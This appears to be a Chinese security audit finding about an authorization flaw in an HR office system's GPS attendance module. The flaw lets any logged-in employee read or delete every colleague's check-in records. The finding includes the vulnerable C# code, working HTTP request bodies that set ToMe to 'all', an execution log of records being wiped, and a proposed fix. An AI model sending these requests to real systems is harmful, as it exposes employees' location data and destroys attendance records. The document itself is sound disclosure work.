# M-2 `Office_GPSSign` 的 `ToMe` 参数可绕 → 越权读/删全员考勤

| 项 | 值 |
|---|---|
| **严重性** | Medium (CVSS 3.1 估算 7.1 — `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:L/A:N`) |
| **漏洞类型** | CWE-639 越权访问 / CWE-863 授权逻辑错误 |
| **前置条件** | 任意已登录账号 |
| **影响** | 读取全员考勤位置轨迹；**删除/篡改全员考勤记录** |
| **位置** | `src_HRTL_Office/HRTL_Office/Office_GPSSign.cs:465-490`（`Get_Where`），被 `Get_List` / `Delete` / `Update` / `Get_Statistics` 共用 |
| **PCAP** | `pcap/M2-gpssign-idor.pcapng`（16.1 KB） |
| **执行日志** | `pcap/M2-gpssign-idor.log` |
| **重放脚本** | `probe_M2.sh` |
| **状态** | 已在本地实例复现 |

---

## 1. 漏洞代码

`Office_GPSSign.cs:465-490`：

```csharp
private async Task<string> Get_Where(Input hr)
{
    string text = "";
    if (hr.ToMe == "ToMe")                       // ← 唯一的隔离判断
    {
        text = "[UserName]='" + sc.DBstr(await sc.Get_UserName()) + "' COLLATE NOCASE";
    }
    else
    {
        text += "[ID]>0";                        // ← 等于"看全部"
    }
    ...
```

写法是"白名单判断反了"：与 `Client.cs` 的 `if (userName != "admin")` 相反，这里只有**精确等于** `"ToMe"` 才会加隔离条件。

而 `hr.ToMe` 是请求体里的字段 —— 传 `"all"`、`""`、`"x"` 任意非 `"ToMe"` 值都落进 `else` 分支。

关键：`Get_Where` 被四个命令共用：

| 命令 | 方法 | 后果 |
|---|---|---|
| `Get_List` | `Get_List` | 读全员考勤 |
| `Get_Statistics` | `Get_Statistics` | 读全员统计 |
| `Delete` | `Set_Delete`（`:244`） | **删全员考勤** |
| `Update` | `Set_Update`（`:229`） | **改全员小旗子标记** |

```csharp
// Office_GPSSign.cs:244
string sql = "DELETE FROM [HR_Office_GPSSign] WHERE " + await Get_Where(hr);
```

## 2. 利用与证据

```http
# ① 正常：只看自己
FormName=Office_GPSSign&Command=Get_List
Data={"ToMe":"ToMe","PageIndex":1,"PageSize":10}
→ 行数: 1

# ② 越权读：ToMe 传非 "ToMe"
Data={"ToMe":"all","PageIndex":1,"PageSize":10}
→ 行数: 2  （乙的打卡位置、甲的打卡位置）

# ③ 越权删：同一个绕过用在 Delete 上
FormName=Office_GPSSign&Command=Delete
Data={"ToMe":"all"}
→ 全员考勤被清空（记录数 2 → 0）
```

执行日志：

```
-- 甲 ToMe=ToMe (仅自己) --
行数: 1
-- 甲 ToMe=all (绕过后为 [ID]>0) --
行数: 2
   乙的打卡位置
   甲的打卡位置
-- 甲以 ToMe=all 删除全部考勤 --
-- 删除后剩余记录数 --
0
```

## 3. 危害

- **隐私**：全员 GPS 打卡位置（经纬度 + 地址 + IP）可被任意员工批量拉取，属于敏感个人信息；
- **数据完整性**：可批量删除考勤记录 —— 直接用于**掩盖迟到早退**或**销毁他人考勤证据**；
- 可篡改 `Start_Flag` / `End_Flag`（考勤"小旗子"标记），影响考勤审核结果；
- 与 **C-2**（提权到 admin）不同，这里**不需要提权**，普通员工即可完成。

## 4. 修复

```csharp
private async Task<string> Get_Where(Input hr)
{
    string me = await sc.Get_UserName();
    // 默认就是"只看自己"；只有管理员可显式请求全部
    if (hr.ToMe == "ToMe" || me != "admin")
        return "[UserName]='" + ... + "' COLLATE NOCASE";
    return "[ID]>0";
}
```

要点：

1. **默认拒绝**：隔离条件必须是默认值，放行必须是显式的管理员分支；
2. `ToMe` 这类"开关型"参数不要用字符串比较判断权限，改为 `bool` 且由服务端根据角色决定；
3. `Delete` / `Update` 这类破坏性操作应**单独**做归属校验，不要复用查询用的 `Get_Where`；
4. 考勤数据建议增加软删除 + 操作审计（谁删的、删了谁的）。
